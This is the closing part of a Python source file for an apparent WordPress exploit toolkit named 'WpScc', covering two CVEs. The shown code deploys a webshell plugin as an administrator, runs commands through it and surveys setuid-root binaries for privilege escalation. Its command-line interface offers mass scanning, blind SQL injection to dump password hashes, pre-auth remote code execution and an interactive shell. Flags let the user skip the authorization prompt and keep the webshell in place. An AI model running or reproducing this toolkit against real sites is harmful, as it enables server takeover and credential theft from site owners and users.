        good("administrator created: %s / %s" % (user, pw))

    sess = AdminSession(url)
    if not sess.login(user, pw):
        bad("login failed")
        return 1
    good("authenticated")
    path = sess.deploy()

    outputs = {}
    for label, cmd in commands:
        out = sess.run(path, cmd)
        if out is not None:
            outputs[label] = out.strip()

    # cleanup
    if not args.no_cleanup:
        sess.run(path, "rm -f %s" % path)
        warn("cleanup: removed dropped plugin file")
    if created:
        warn("cleanup: remove administrator %r" % created.username)

    # assess
    def _bool_line(text, needle):
        return any(line.strip() == needle for line in (text or "").splitlines())

    supported_archs = {"x86_64", "i386", "i686", "armv5l", "armv6l",
                       "armv7l", "arm", "aarch64"}
    uid_text = outputs.get("uid", "")
    uname = outputs.get("uname", "").lower()
    arch = (outputs.get("arch", "").strip().splitlines() or [""])[-1].strip()
    py = outputs.get("python", "")
    af_alg = outputs.get("af_alg", "")
    suid = outputs.get("suid_scan", "")
    crypto = outputs.get("crypto", "")

    uid_match = re.search(r"uid=(\d+)|^(\d+)$", uid_text, re.M)
    uid = next((g for g in uid_match.groups() if g), None) if uid_match else None
    suid_lines = [l.strip() for l in suid.splitlines() if l.strip().startswith("/")]

    checks = [
        ("remote-code-execution", "confirmed" if uid_text else "unknown",
         bool(uid_text)),
        ("non-root-web-user", "uid=%s" % uid if uid else "unknown",
         uid is not None and uid != "0"),
        ("linux-kernel", outputs.get("uname", "").strip() or "unknown",
         "linux" in uname),
        ("supported-architecture", arch or "unknown", arch in supported_archs),
        ("python-runtime", py.strip() or "not found",
         "Python " in py or re.search(r"\b3\.\d+\.\d+\b", py)),
        ("af_alg-authencesn", (af_alg.strip() or crypto.strip() or "not available"),
         _bool_line(af_alg, "AF_ALG_AUTHENCESN_OK") or "authencesn" in crypto),
        ("setuid-root-targets", "%d found" % len(suid_lines), bool(suid_lines)),
    ]
    exploitable = all(ok for _, _, ok in checks)

    print("\n[+] RCE confirmed; root escalation prerequisite report:")
    for name, detail, ok in checks:
        mark = "OK" if ok else "NO"
        print("    %-24s %-3s %s" % (name, mark, detail))
    if suid_lines:
        print("\n[*] setuid-root candidates (first %d):" % len(suid_lines))
        for p in suid_lines:
            print("    %s" % p)
    container = outputs.get("container", "").strip()
    if container:
        print("\n[*] container indicators:\n%s" % container)
    print()
    if exploitable:
        good("root-prereq: prerequisites appear present for manual copyfail validation.")
        info("No local privilege escalation was executed by this command.")
        return 0
    bad("root-prereq: one or more prerequisites are missing or unconfirmed.")
    info("No local privilege escalation was executed by this command.")
    return 1


# ══════════════════════════════════════════════════════════════════════════════
# CLI
# ══════════════════════════════════════════════════════════════════════════════

def main():
    ap = argparse.ArgumentParser(
        prog="WpScc",
        description="WpScc -- WordPress exploit chain toolkit "
                    "(CVE-2026-60137 / CVE-2026-63030) authorized testing only",
        epilog="Exactly one mode flag is required. Examples:\n"
               "  python WpScc.py --scan 192.168.1.0/24 -t 20\n"
               "  python WpScc.py --scan host1 host2 -f targets.txt -j\n"
               "  python WpScc.py --check http://target.com\n"
               "  python WpScc.py --dump http://target.com --query \"SELECT user_login,user_pass FROM wp_users\"\n"
               "  python WpScc.py --dump http://target.com --preset users\n"
               "  python WpScc.py --read http://target.com --preset version\n"
               "  python WpScc.py --read http://target.com --expr \"@@version\"\n"
               "  python WpScc.py --shell http://target.com --user admin --password 'P@ss!' --cmd id\n"
               "  python WpScc.py --shell http://target.com --user admin --password 'P@ss!' -i\n"
               "  python WpScc.py --rce http://target.com --cmd id\n"
               "  python WpScc.py --rce http://target.com -i\n"
               "  python WpScc.py --sqli http://target.com --endpoint '/?batch=1' --param author_not_in\n"
               "  python WpScc.py --root-prereq http://target.com --user admin\n"
               "\n"
               "  Dev Is Ka01nq || Fsociety",
        formatter_class=argparse.RawDescriptionHelpFormatter)

    mode = ap.add_mutually_exclusive_group(required=True)
    mode.add_argument("--scan", action="store_const", dest="mode", const="scan",
                      help="mass fingerprint: WP version, XML-RPC, REST batch, "
                           "user enumeration, plugin/theme detection (-f for list, "
                           "-j for JSON)")
    mode.add_argument("--check", action="store_const", dest="mode", const="check",
                      help="validate author__not_in SQLi on a single target: "
                           "detects vulnerable WP version, tests content-based "
                           "and time-based oracle, reports margin and confidence")
    mode.add_argument("--dump", action="store_const", dest="mode", const="dump",
                      help="extract database contents via blind SQLi: "
                           "use --preset users/db_user/version/database/siteurl "
                           "or --query for custom SQL (e.g. SELECT user_login FROM wp_users)")
    mode.add_argument("--read", action="store_const", dest="mode", const="read",
                      help="extract a single SQL scalar via time-based blind "
                           "bit-by-bit extraction: --preset or --expr/--query")
    mode.add_argument("--shell", action="store_const", dest="mode", const="shell",
                      help="full RCE chain: login with admin creds, upload webshell "
                           "plugin, execute commands (-i for interactive shell, "
                           "--no-cleanup to keep plugin)")
    mode.add_argument("--rce", action="store_const", dest="mode", const="rce",
                      help="pre-auth RCE via wp-auth.php timing side-channel: "
                           "no admin creds needed, detects RCE by measuring "
                           "response time differences with SLEEP payload")
    mode.add_argument("--sqli", action="store_const", dest="mode", const="sqli",
                      help="standalone blind SQLi against author__not_in parameter "
                           "(CVE-2026-60137): content-based (--true-contains) or "
                           "time-based, use --endpoint and --param to configure")
    mode.add_argument("--root-prereq", action="store_const", dest="mode",
                      const="root-prereq",
                      help="after shell access: check SUID binaries, capabilities, "
                           "sudo config, container indicators for root escalation")

    ap.add_argument("targets", nargs="*",
                    help="target URL (single, for all modes) or host list (--scan)")
    ap.add_argument("url", nargs="?", default=None, help=argparse.SUPPRESS)

    # ── scan options
    scan = ap.add_argument_group("scan options (--scan)")
    scan.add_argument("-f", "--file", help="file with one host/URL per line")
    scan.add_argument("-j", "--json", action="store_true",
                      help="output results as JSON array")
    scan.add_argument("-t", "--threads", type=int, default=10,
                      help="concurrent scan workers (default: 10)")

    # ── shared options
    shared = ap.add_argument_group("shared options (all modes)")
    shared.add_argument("--timeout", type=float, default=DEFAULT_TIMEOUT,
                        help="HTTP request timeout in seconds (default: %g)"
                             % DEFAULT_TIMEOUT)
    shared.add_argument("--proxy", help="HTTP proxy, e.g. http://127.0.0.1:8080")
    shared.add_argument("-H", "--header", action="append", metavar="'K: V'",
                        help="extra request header (repeatable, e.g. "
                             "-H 'Authorization: Bearer xyz')")

    # ── SQLi options (--check / --dump / --read / --sqli)
    sqli = ap.add_argument_group("SQLi options (--check/--dump/--read/--sqli)")
    sqli.add_argument("--prefix", default="wp_",
                      help="DB table prefix (default: wp_)")
    sqli.add_argument("--delay", type=float, default=DEFAULT_DELAY,
                      help="SLEEP seconds for time-based oracle (default: %g)"
                           % DEFAULT_DELAY)
    sqli.add_argument("--repeats", type=int, default=1,
                      help="median of N probes per bit (raise on noisy links)")

    # ── sqli-specific options
    sqli2 = ap.add_argument_group("standalone SQLi options (--sqli)")
    sqli2.add_argument("--endpoint", default=None,
                       help="facilitating sink path, e.g. '/?batch=1' or "
                            "'/?wp2shell_faccheck=1'")
    sqli2.add_argument("--param", default=None,
                       help="request param reaching WP_Query author__not_in, "
                            "e.g. 'author_not_in'")
    sqli2.add_argument("--true-contains", default=None,
                       help="substring present only when rows match; enables "
                            "fast boolean-based extraction instead of time-based")

    # ── read options
    read = ap.add_argument_group("extraction options (--read/--dump)")
    read.add_argument("--preset", default="users",
                      help="named extraction preset (default: users)\n"
                           "  version  - WP version string\n"
                           "  database - DB name\n"
                           "  db_user  - DB connection user\n"
                           "  users    - admin:password_hash pairs\n"
                           "  siteurl  - site URL")
    read.add_argument("--expr",
                      help="raw SQL scalar to extract (--read), "
                           "e.g. 'SELECT @@version'")
    read.add_argument("--query",
                      help='custom full SQL query (--dump), '
                           'e.g. "SELECT user_login FROM wp_users"')
    read.add_argument("--max-len", type=int, default=128,
                      help="max characters to extract (default: 128)")

    # ── shell / rce options
    sh = ap.add_argument_group("shell & RCE options (--shell/--rce)")
    sh.add_argument("--user", default="admin",
                    help="admin username for --shell (default: admin)")
    sh.add_argument("--password",
                    help="admin plaintext password for --shell "
                         "(omit to attempt pre-auth plugin creation)")
    sh.add_argument("--cmd", default="id",
                    help="command to execute (default: id)")
    sh.add_argument("-i", "--interactive", action="store_true",
                    help="interactive command loop with CWD tracking")
    sh.add_argument("--no-cleanup", action="store_true",
                    help="leave the webshell plugin in place after --shell")
    sh.add_argument("-y", "--yes", action="store_true",
                    help="skip authorization prompt for destructive actions")
    sh.add_argument("--authorized", action="store_true",
                    help="assert you have authorization (suppresses prompt)")

    # ── rce timing
    rce = ap.add_argument_group("pre-auth RCE tuning (--rce)")
    rce.add_argument("--sleep", type=float, default=4.0,
                     help="injected SLEEP seconds (default: 4)")
    rce.add_argument("--rounds", type=int, default=3,
                     help="median over N timing probes (default: 3)")
    rce.add_argument("--route", choices=("auto", "rest-route", "wp-json"),
                     default="auto",
                     help="batch REST route form (default: auto-detect)")

    args = ap.parse_args()

    _banner()

    # resolve target URL from positional args or --targets
    all_targets = list(args.targets)
    if hasattr(args, "url") and args.url:
        args.url = args.url
    elif args.mode == "scan":
        args.url = None
    elif all_targets:
        args.url = all_targets[0]
    else:
        ap.error("--%s requires a target URL" % args.mode)

    # inject hosts for scan mode
    args.hosts = all_targets

    if args.mode in ("shell", "root-prereq") and args.password is None and not args.user:
        pass  # will attempt pre-auth creation

    handlers = {
        "scan": cmd_scan,
        "check": cmd_check,
        "dump": cmd_dump,
        "read": cmd_read,
        "sqli": cmd_sqli,
        "shell": cmd_shell,
        "rce": cmd_rce,
        "root-prereq": cmd_root_prereq,
    }
    try:
        sys.exit(handlers[args.mode](args))
    except urllib.error.URLError as e:
        bad("request error: %s" % e)
        sys.exit(4)


if __name__ == "__main__":
    main()
